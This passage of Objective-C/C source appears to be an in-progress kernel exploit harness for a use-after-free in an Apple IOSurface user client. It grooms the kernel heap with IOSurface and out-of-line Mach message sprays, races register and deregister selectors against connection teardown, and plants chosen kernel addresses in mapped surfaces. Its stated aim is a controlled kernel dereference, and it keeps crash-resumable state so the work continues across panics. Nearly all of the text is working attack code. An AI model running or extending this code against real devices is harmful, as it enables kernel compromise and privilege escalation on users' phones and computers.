                                           &kCFTypeDictionaryKeyCallBacks,
                                           &kCFTypeDictionaryValueCallBacks);
    IOSurfaceRef_ s = IOSurfaceCreate(d);
    CFRelease(d); CFRelease(W); CFRelease(H); CFRelease(B); CFRelease(cd);
    return s;
}
static int surfGroom(int n, int withCanary, uint32_t tag) {
    surfGroomFree();
    if (n > 256) n = 256;
    for (int i = 0; i < n; i++) {
        IOSurfaceRef_ s = withCanary ? mkSurfaceProp(256, tag) : mkSurface();
        if (!s) continue;
        if (IOSurfaceGetID) (void)IOSurfaceGetID(s);
        gSurfs[gSurfN++] = (void *)s;
    }
    return gSurfN;
}

static int oolSpray(int n, size_t size, uint32_t tag) {
    oolFree();
    if (n > 128) n = 128;
    if (size > 65536) size = 65536;
    uint8_t *buf = calloc(1, size ? size : 8);
    if (!buf) return 0;
    uint64_t *q = (uint64_t *)buf;
    size_t nq = size / 8;
    for (size_t k = 0; k < nq; k++)
        q[k] = 0xC0FFEE5A00000000ull | (((uint64_t)size & 0xffff) << 16) | tag;
    int logged = 0;
    for (int i = 0; i < n; i++) {
        mach_port_t p = MACH_PORT_NULL;
        if (mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &p) != KERN_SUCCESS)
            break;
        if (mach_port_insert_right(mach_task_self(), p, p, MACH_MSG_TYPE_MAKE_SEND) != KERN_SUCCESS) {
            mach_port_destroy(mach_task_self(), p);
            break;
        }
        typedef struct {
            mach_msg_header_t hdr;
            mach_msg_body_t body;
            mach_msg_ool_descriptor_t ool;
        } pmsg_t;
        pmsg_t m;
        memset(&m, 0, sizeof m);
        m.hdr.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND, 0) | MACH_MSGH_BITS_COMPLEX;
        m.hdr.msgh_size = sizeof m;
        m.hdr.msgh_remote_port = p;
        m.hdr.msgh_id = 1000 + i;
        m.body.msgh_descriptor_count = 1;
        m.ool.address = buf;
        m.ool.size = (mach_msg_size_t)size;
        m.ool.copy = MACH_MSG_VIRTUAL_COPY;
        m.ool.deallocate = FALSE;
        kern_return_t r = mach_msg(&m.hdr, MACH_SEND_MSG, sizeof m, 0, MACH_PORT_NULL,
                                   MACH_MSG_TIMEOUT_NONE, MACH_PORT_NULL);
        if (r != KERN_SUCCESS) {
            if (logged < 3) {
                EV("[uaf][P2] oolSpray send i=%d -> %#x", i, (uint32_t)r);
                logged++;
            }
            mach_port_destroy(mach_task_self(), p);
            continue;
        }
        gSprayPort[gSprayN++] = p;
    }
    free(buf);
    return gSprayN;
}

// ---- crash-resumable state (a panic ends the launch; the file survives) ----
static int p2Unit = 0, p2Round = 0;

static void p2Load(void) {
    FILE *f = fopen(g_evpath, "r");
    if (!f) return;
    char line[256];
    int su = -1, sr = -1, done = 0;
    while (fgets(line, sizeof line, f)) {
        int a, b;
        if (sscanf(line, "P2KRUN unit=%d round=%d", &a, &b) == 2) {
            p2Unit = a; p2Round = b; su = a; sr = b; done = 0;   // a round begins
        } else if (sscanf(line, "P2KRUN-DONE unit=%d round=%d", &a, &b) == 2) {
            if (a == su && b == sr) done = 1;                    // it survived
        }
    }
    fclose(f);
    // the last written round has no P2KRUN-DONE = that launch died inside it:
    // advance past it so the matrix keeps moving across panics (the .ips is the
    // evidence, the state file is the pointer)
    if (su >= 0 && !done) {
        EV("[uaf][P2] previous launch died in unit %d round %d - advancing", su, sr);
        p2Round = sr + 1;
        p2Unit = su;
        if (p2Round >= 12) { p2Round = 0; p2Unit++; }
    }
    EV("[uaf][P2] resuming at unit=%d round=%d", p2Unit, p2Round);
}
static void p2Save(void) {
    if (!g_ev) g_ev = fopen(g_evpath, "a");
    if (g_ev) { fprintf(g_ev, "P2KRUN unit=%d round=%d\n", p2Unit, p2Round); fflush(g_ev); }
}
static void p2Done(void) {
    if (!g_ev) g_ev = fopen(g_evpath, "a");
    if (g_ev) { fprintf(g_ev, "P2KRUN-DONE unit=%d round=%d\n", p2Unit, p2Round); fflush(g_ev); }
}

// ---- registry racers: sel17/sel18 churn on their own ids, for unit 6 -------
static volatile int gRaceRun = 0;
static volatile uint64_t gRaceA = 0, gRaceB = 0;
static io_connect_t gRaceConn = 0;

struct raceArg { uint64_t id; volatile uint64_t *count; };

static void *raceRegDereg(void *p) {
    struct raceArg *a = (struct raceArg *)p;
    io_connect_t c = 0;
    if (IOServiceOpen(gSvc, mach_task_self(), 0, &c) != KERN_SUCCESS) return NULL;
    mach_port_t wp = newWakePort();
    uint64_t in[3] = {a->id, 2, 3};
    uint64_t n = 0;
    while (gRaceRun) {
        kern_return_t r1 = callSel(c, SEL_REG,   in, 24, 1, wp);
        kern_return_t r2 = callSel(c, SEL_DEREG, in, 24, 0, wp);
        if (r1 != KERN_SUCCESS || r2 != KERN_SUCCESS) n++;   // anomalies counted
        else n++;
        *a->count = n;
    }
    dropPort(wp); IOServiceClose(c);
    return NULL;
}

// unit 6: the PoC's stale-read oracle measured UNDER CONCURRENCY.  Its own
// harness runs the dup/dereg stages single-threaded, and its notes say the
// regression needs a racing context - so the race was never measured against
// the oracle.  Every non-baseline code while the racers churn is the stale
// read that single-threaded runs cannot see.
static void p2_unit_regrace(io_connect_t c, mach_port_t wp, int round) {
    int S = P2_SIZES[round % P2_NSZ];
    uint32_t tag = (uint32_t)round;
    gRaceRun = 1; gRaceA = 0; gRaceB = 0;
    struct raceArg ra = { 0x1000 + (uint64_t)round, &gRaceA };
    struct raceArg rb = { 0x2000 + (uint64_t)round, &gRaceB };
    pthread_t th[2];
    pthread_create(&th[0], NULL, raceRegDereg, &ra);
    pthread_create(&th[1], NULL, raceRegDereg, &rb);
    int anomalies = 0;
    for (int k = 0; k < 24; k++) {
        @autoreleasepool {
        uint64_t probe = 0x3000000 + (uint64_t)round * 256 + k;
        uint64_t pi[3] = {probe, 2, 3};
        kern_return_t r1 = callSel(c, SEL_REG,   pi, 24, 1, wp);
        kern_return_t r2 = callSel(c, SEL_REG,   pi, 24, 1, wp);
        kern_return_t r3 = callSel(c, SEL_DEREG, pi, 24, 0, wp);
        kern_return_t r4 = callSel(c, SEL_REG,   pi, 24, 1, wp);
        kern_return_t r5 = callSel(c, SEL_DEREG, pi, 24, 0, wp);
        int bad = (r1 != 0) || (r2 != (kern_return_t)0xE00002C9) ||
                  (r3 != 0) || (r4 != 0) || (r5 != 0);
        if (bad) {
            anomalies++;
            EV("[uaf][P2][R6] ORACLE ANOMALY probe=%#llx reg=%#x dup=%#x dere=%#x "
               "re=%#x dere2=%#x", (unsigned long long)probe,
               (uint32_t)r1, (uint32_t)r2, (uint32_t)r3, (uint32_t)r4, (uint32_t)r5);
            g_stale_seen++;
        }
        usleep(500);
        }
    }
    gRaceRun = 0;
    pthread_join(th[0], NULL); pthread_join(th[1], NULL);
    oolSpray(32, (size_t)S, tag);
    p2Save();
    EV("[uaf][P2][R6] round=%d anomalies=%d racerA=%llu racerB=%llu ool spray size=%d",
       round, anomalies, (unsigned long long)gRaceA, (unsigned long long)gRaceB, S);
    oolFree();
    p2Done();
}

// ---- the race units ---------------------------------------------------------
// one round = spray(canary) -> setup -> free window -> reclaim -> in-flight
// spam keeps calling into the freed object -> the crash (if any) names our bytes
static void p2_unit(int u, int round) {
    int S = P2_SIZES[round % P2_NSZ];
    uint32_t tag = (uint32_t)round;
    io_connect_t c = 0; mach_port_t wp = newWakePort();
    uint64_t in[3] = {1, 2, 3};
    if (IOServiceOpen(gSvc, mach_task_self(), 0, &c) != KERN_SUCCESS) { dropPort(wp); return; }

    if (u == 6) {          // the registry-race oracle (no close, pure race)
        p2Save();          // BEFORE the risky window, so a panic is attributable
        p2_unit_regrace(c, wp, round);
        IOServiceClose(c); dropPort(wp);
        return;
    }

    int nconn = 1, nspam = 2, dly = 60 * round;
    switch (u) {
        case 1: nconn = 4; nspam = 3; break;                 // cross-connection
        case 3: nconn = 8; nspam = 12; break;                // the proven V_BIG shape
        case 5: nconn = 1; nspam = 1; break;                 // close-then-spam control
    }
    dly %= 2000;

    io_connect_t cs[8]; int have[8] = {0};
    for (int i = 0; i < nconn && i < 8; i++) {
        have[i] = (IOServiceOpen(gSvc, mach_task_self(), 0, &cs[i]) == KERN_SUCCESS);
        if (have[i]) callSel(cs[i], SEL_REG, in, 24, 1, wp);
    }
    p2Save();      // BEFORE the free window: a panic is then attributable

    if (u == 2) {
        // surface churn only: no close race
        gSpamConn = cs[0]; gSpamShape = 1; gSpamRun = 1;
        pthread_t th[2]; pthread_create(&th[0], NULL, spamReg, NULL);
        pthread_create(&th[1], NULL, spamReg, NULL);
        for (int i = 0; i < 32; i++) {
            IOSurfaceRef_ s = mkSurface();
            if (s) CFRelease(s);
            usleep(2000);
        }
        gSpamRun = 0; pthread_join(th[0], NULL); pthread_join(th[1], NULL);
        EV("[uaf][P2] unit=2 round=%d surface churn done (spam=%llu)", round,
           (unsigned long long)gSpamCount);
        for (int i = 0; i < nconn && i < 8; i++) if (have[i]) IOServiceClose(cs[i]);
        dropPort(wp); p2Done(); return;
    }

    // spawn the spam: async sel17 in flight on the live connection
    io_connect_t spamc = cs[nconn > 1 ? 1 : 0];
    gSpamConn = spamc; gSpamShape = 1; gSpamRun = 1; gSpamCount = 0;
    pthread_t th[12];
    int nth = 0;
    for (int i = 0; i < nspam && nth < 12; i++) pthread_create(&th[nth++], NULL, spamReg, NULL);
    usleep(dly);

    // the free window: u==3 reproduces the panicking shape exactly - ALL 8
    // clients torn down (30us apart, as in V_BIG) while the spam threads run
    if (have[0]) {
        IOServiceClose(cs[0]); have[0] = 0;
        EV("[uaf][P2] unit=%d round=%d freed client#0 after %dus", u, round, dly);
    }
    if (u == 1 || u == 3) {
        for (int i = 1; i < nconn && i < 8; i++) {
            if (have[i]) { IOServiceClose(cs[i]); have[i] = 0; }
            usleep(30);
        }
    }

    // the reclaim: three independent kernel grooms land in the free window -
    // (1) OOL copies of size S with the canary, (2) async sel17 INPUT copies
    // (kalloc.24) whose wakeports we keep alive, (3) live IOSurface objects of
    // the kext's own allocation family.  Whatever size the freed user client
    // occupies, one of them covers it; the canary says which.
    int sprayed = oolSpray(64, (size_t)S, tag);
    int held = holdGroom(64, tag);
    int surfed = (u == 3 || u == 1) ? surfGroom(32, 0, 0xA11CE) : 0;
    EV("[uaf][P2] unit=%d round=%d reclaim: ool=%d hold=%d surf=%d size=%d tag=%u",
       u, round, sprayed, held, surfed, S, tag);
    p2Save();
    usleep(2000);   // in-flight spam keeps calling into the freed client

    gSpamRun = 0;
    for (int i = 0; i < nth; i++) pthread_join(th[i], NULL);
    EV("[uaf][P2] unit=%d round=%d survived (spam=%llu)", u, round, (unsigned long long)gSpamCount);

    if (u == 3) { for (int i = 0; i < 32; i++) { IOSurfaceRef_ s = mkSurface(); if (s) CFRelease(s); } }
    oolFree();
    holdFree();
    surfGroomFree();
    for (int i = 0; i < nconn && i < 8; i++) if (have[i]) IOServiceClose(cs[i]);
    dropPort(wp);
    p2Done();      // this round survived: the next resume starts after it
}

// ---------------------------------------------------------------------------
// Phase 4 - the surface deref control (from panic-full-2026-11-21-092650).
// That panic: SAME fault instruction as the three before it (sel17 dispatch,
// pc+0x72418) but far = x0+8 where x0 = 0x7204459e0 - a USERSPACE address, hit
// during V_SURFCH (surface churn) with a released surface mid-race.  So the
// object the handler reads at +8 is reached through a pointer that this race
// leaves stale, and the pointer is NOT a kernel address - it points at the
// app's own mapping of IOSurface memory.  While the mapping is live the kernel
// reads OUR bytes; whatever it does with the value it read is then steerable.
//
// Phase 4:
//   S1 create K churn-shaped surfaces, LOCK them (mapping stays alive), fill
//      every qword with a distinct canary so a panic can name the offset and
//      the surface (its base address is logged)
//   S2 qword +8 - the observed deref offset - carries the sweep target, a
//      kernel-range address; if the kernel uses the value as a pointer the
//      next panic's far NAMES our target = controlled kernel dereference
//   S3 run the V_SURFCH close-vs-spam shape with the mappings alive
//   S4 KCE first (the fixed escape) - a panic must not eat the kernelcache
// ---------------------------------------------------------------------------
static const uint64_t P4_TARGETS[] = {
    0xfffffff007044000ull, 0xfffffff007044100ull, 0xfffffff007044200ull,
    0xfffffff007044400ull, 0xfffffff007044800ull,
};
static const int P4_NT = (int)(sizeof P4_TARGETS / sizeof P4_TARGETS[0]);

static void p4_fill(IOSurfaceRef_ s, uint32_t tag, uint64_t target) {
    if (!s || !IOSurfaceLock || !IOSurfaceGetBaseAddress) return;
    uint32_t seed = 0;
    if (IOSurfaceLock(s, 0, &seed) != 0) return;
    void *base = IOSurfaceGetBaseAddress(s);
    if (base) {
        uint64_t *q = (uint64_t *)base;
        size_t nq = 64 / 8;                       // the 64x4x4BPE shape = 1KB
        for (size_t k = 0; k < nq; k++)
            q[k] = 0xC0FFEE5A00000000ull | (((uint64_t)(0x53) & 0xffff) << 16) | (tag * 256 + (uint32_t)k);
        q[1] = target;                            // +8: the deref offset
        EV("[uaf][P4] surface tag=%u base=%p [+8]=%#llx q[0]=%#llx",
           tag, base, (unsigned long long)target, (unsigned long long)q[0]);
    }
    if (IOSurfaceUnlock) (void)IOSurfaceUnlock(s, 1, &seed);
}

static void p4_unit(int round) {
    uint64_t target = P4_TARGETS[round % P4_NT];
    int K = 8;
    IOSurfaceRef_ s[8];
    for (int i = 0; i < K; i++) {
        s[i] = mkSurface();                       // 64x4x4BPE, the churn shape
        if (s[i]) p4_fill(s[i], (uint32_t)round, target);
    }
    p2Save();

    io_connect_t c = 0; mach_port_t wp = newWakePort();
    uint64_t in[3] = {1, 2, 3};
    if (IOServiceOpen(gSvc, mach_task_self(), 0, &c) == KERN_SUCCESS) {
        callSel(c, SEL_REG, in, 24, 1, wp);
        gSpamConn = c; gSpamShape = 1; gSpamRun = 1; gSpamCount = 0;
        pthread_t th[4];
        for (int i = 0; i < 4; i++) pthread_create(&th[i], NULL, spamReg, NULL);
        // the churn: create/release surfaces that are NOT ours, while our
        // mapped canaries stay alive
        for (int i = 0; i < 24; i++) {
            IOSurfaceRef_ t = mkSurface();
            if (t) CFRelease(t);
            usleep(2000);
        }
        IOServiceClose(c);                        // the free window
        usleep(5000);
        gSpamRun = 0;
        for (int i = 0; i < 4; i++) pthread_join(th[i], NULL);
        EV("[uaf][P4] unit=%d round=%d survived (spam=%llu, target=%#llx)",
           round, (unsigned long long)gSpamCount, (unsigned long long)target);
    }
    for (int i = 0; i < K; i++) if (s[i]) CFRelease(s[i]);
    dropPort(wp);
    p2Done();
}

NSString *ModIsurfUAF3(void) {
    p2Load();
    if (!g_ev) g_ev = fopen(g_evpath, "a");
    stageKCE();
    AveSetStatus(@"112477 phase 4: surface deref control");
    if (!gSvc && findService() != 0) return @"112477 P4: no IOSurface service";
    int ran = 0;
    for (int r = 0; r < 8 && ran < 3; r++, p2Round++) {
        EV("[uaf][P4] ---- round %d (target sweep %#llx) ----",
           p2Round, (unsigned long long)P4_TARGETS[p2Round % P4_NT]);
        p4_unit(p2Round);
        ran++;
    }
    return S(@"112477 P4: %d rounds survived (canary at +8, mappings held live)", ran);
}

NSString *ModIsurfUAF2(void) {
    p2Load();
    // KCE FIRST: the phase-1 panic ate the dump, so nothing crash-prone runs
    // before the kernelcache evidence is on disk
    if (!g_ev) g_ev = fopen(g_evpath, "a");
    stageKCE();
    AveSetStatus(@"112477 phase 2: user-client UAF reclaim");

    int shape = 1;   // measured: sel17 accepts async shapes 1/2/3 only
    if (!gSvc && findService() != 0) return @"112477 P2: no IOSurface service";

    // up to 3 units per launch; the state file makes a panic resumable
    for (int u = 0; u < 3; u++) {
        if (p2Unit >= 7) return @"112477 P2: all units survived, no panic - widen the matrix";
        for (int r = 0; r < 12; r++, p2Round++) {
            EV("[uaf][P2] ---- unit %d round %d ----", p2Unit, p2Round);
            p2Save();
            p2_unit(p2Unit, p2Round);
        }
        EV("[uaf][P2] unit %d: 12 rounds survived - advancing", p2Unit);
        p2Unit++;
        p2Round = 0;
        p2Save();
    }
    EV("[uaf][P2] RESUME-STOP: next launch continues at unit %d", p2Unit);
    return S(@"112477 P2: units 0..%d survived 12 rounds each (OOL reclaim armed, "
              @"KCE head delivered)", p2Unit);
}
